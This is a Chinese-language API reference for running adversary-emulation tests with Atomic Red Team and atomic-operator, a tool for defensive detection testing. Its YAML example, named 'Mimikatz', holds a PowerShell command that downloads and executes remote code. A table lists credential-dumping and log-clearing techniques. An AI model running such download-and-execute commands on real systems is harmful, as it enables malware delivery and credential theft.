# API 参考：使用 Atomic Red Team 执行威胁模拟

## atomic-operator（Python）

```python
from atomic_operator import AtomicOperator

operator = AtomicOperator()
# 运行指定技术
operator.run(
    technique="T1059.001",
    atomics_path="./atomic-red-team/atomics",
    test_numbers=[1],
)
# 使用自定义输入运行
operator.run(technique="T1059.001", input_arguments={"command": "whoami"})
```

## 原子测试 YAML 格式

```yaml
attack_technique: T1059.001
display_name: "PowerShell"
atomic_tests:
  - name: "Mimikatz"
    description: "下载并运行 mimikatz"
    supported_platforms: [windows]
    executor:
      name: powershell
      command: |
        IEX (New-Object Net.WebClient).DownloadString('#{url}')
      cleanup_command: |
        Remove-Item #{output_file}
    input_arguments:
      url:
        description: "下载 URL"
        type: url
        default: "https://example.com/test"
```

## 关键 CLI 命令

```bash
# 克隆原子测试库
git clone https://github.com/redcanaryco/atomic-red-team

# 安装 operator
pip install atomic-operator

# 列出指定技术的测试
ls atomic-red-team/atomics/T1059.001/
```

## 覆盖率映射

| 战术 | 示例技术 |
|--------|-------------------|
| 执行（Execution） | T1059.001（PowerShell）、T1059.003（cmd） |
| 持久化（Persistence） | T1053.005（计划任务）、T1547.001（Run 键） |
| 防御规避（Defense Evasion） | T1070.001（清除事件日志） |
| 凭据访问（Credential Access） | T1003.001（LSASS）、T1558.003（Kerberoasting） |

### 参考资料

- Atomic Red Team: https://github.com/redcanaryco/atomic-red-team
- atomic-operator: https://github.com/redcanaryco/atomic-operator
- ATT&CK Navigator: https://mitre-attack.github.io/attack-navigator/
